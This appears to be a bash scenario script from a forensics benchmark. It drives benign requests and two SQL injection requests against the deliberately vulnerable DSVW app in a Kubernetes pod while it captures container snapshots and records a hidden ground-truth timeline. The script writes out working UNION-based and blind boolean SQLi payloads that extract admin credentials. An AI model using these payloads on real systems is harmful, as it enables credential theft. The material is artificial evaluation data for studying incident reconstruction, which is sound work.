#!/usr/bin/env bash
# S1 — SQL injection against DSVW (reproduces the reference paper's SQLi case study).
#
#   sudo bash scenarios/s1_sqli/run.sh [run_id]
#
# Produces, in one shot:
#   groundtruth/<run_id>.json   — true timeline, recorded as the script acts (never shown to models)
#   artifacts/<run_id>/          — the snapshot chain + manifest
# The attack driver and the checkpoint loop run concurrently; ground-truth events are timestamped at the
# instant each HTTP request is issued, from the same wall clock the loop uses.
set -euo pipefail
ROOT="$(cd "$(dirname "$0")/../.." && pwd)"
RUN_ID="${1:-s1-$(date +%Y%m%d-%H%M%S)}"
export KUBECONFIG=${KUBECONFIG:-/etc/kubernetes/admin.conf}
NS=default POD=dsvw CTR=dsvw
GT="python3 $ROOT/scenarios/lib/groundtruth.py"
IP=$(kubectl get svc dsvw -o jsonpath='{.spec.clusterIP}')
BASE="http://$IP:65412"

# attacker/benign source labels are recorded in ground truth, not sent to the model
ask() { curl -s -o /dev/null -w '%{http_code}' "$1"; }

$GT init --run "$RUN_ID" --scenario S1 --incident
$GT note --run "$RUN_ID" --key pids.dsvw --value 1
$GT note --run "$RUN_ID" --key target_ip --value "$IP"

# fresh container so memory holds no request history from a previous run (see reset_dsvw.sh)
bash "$ROOT/scenarios/common/reset_dsvw.sh"
IP=$(kubectl get svc dsvw -o jsonpath='{.spec.clusterIP}'); BASE="http://$IP:65412"

# start the checkpoint chain in the background: every 3s for 36s (~12 snapshots)
sudo rm -rf "$ROOT/artifacts/$RUN_ID"
bash "$ROOT/capture/checkpoint_loop.sh" "$RUN_ID" "$NS" "$POD" "$CTR" 3 36 &
LOOP=$!
sleep 4   # let 1-2 baseline snapshots capture the app before any traffic

# --- scripted timeline -------------------------------------------------------
$GT event --run "$RUN_ID" --actor system \
  --action "DSVW web application running as PID 1, listening on TCP 65412" \
  --effect "Application available to serve HTTP requests" \
  --indicators "dsvw,65412,python" --min-indicators 1

sleep 2
code=$(ask "$BASE/?id=1")
$GT event --run "$RUN_ID" --actor benign \
  --action "Benign client requested /?id=1 (normal catalogue lookup)" \
  --effect "Application returned the row for id=1 (HTTP $code)" \
  --indicators "id=1" --min-indicators 1

sleep 3
code=$(ask "$BASE/?id=2")
$GT event --run "$RUN_ID" --actor benign \
  --action "Benign client requested /?id=2 (normal catalogue lookup)" \
  --effect "Application returned the row for id=2 (HTTP $code)" \
  --indicators "id=2" --min-indicators 1

sleep 3
# UNION-based SQL injection (the exact DSVW UNION case), extracts admin credentials
PAYLOAD="/?id=2%20UNION%20ALL%20SELECT%20NULL%2C%20NULL%2C%20NULL%2C%20(SELECT%20id%7C%7C%27%2C%27%7C%7Cusername%7C%7C%27%2C%27%7C%7Cpassword%20FROM%20users%20WHERE%20username%3D%27admin%27)"
code=$(ask "$BASE$PAYLOAD")
$GT event --run "$RUN_ID" --actor attacker \
  --action "Attacker sent a UNION-based SQL injection in the id parameter targeting the users table" \
  --effect "Injected query executed; admin credential row returned to the attacker (HTTP $code)" \
  --indicators "union,select,injection,sqli,users,admin" --min-indicators 2

sleep 3
# blind boolean SQLi probing the admin password one character at a time
code=$(ask "$BASE/?id=2%20AND%20SUBSTR((SELECT%20password%20FROM%20users%20WHERE%20name%3D%27admin%27)%2C1%2C1)%3D%277%27")
$GT event --run "$RUN_ID" --actor attacker \
  --action "Attacker sent a blind boolean SQL injection testing whether the admin password's first character is '7'" \
  --effect "Application response reveals the condition result, enabling character-by-character password extraction (HTTP $code)" \
  --indicators "substr,password,admin,blind,boolean" --min-indicators 2

sleep 2
$GT finalize --run "$RUN_ID"
wait $LOOP
echo "S1 complete: run_id=$RUN_ID"
echo "  ground truth: groundtruth/$RUN_ID.json"
echo "  artifacts:    artifacts/$RUN_ID/ ($(ls "$ROOT/artifacts/$RUN_ID"/snap*.tar 2>/dev/null | wc -l) snapshots)"
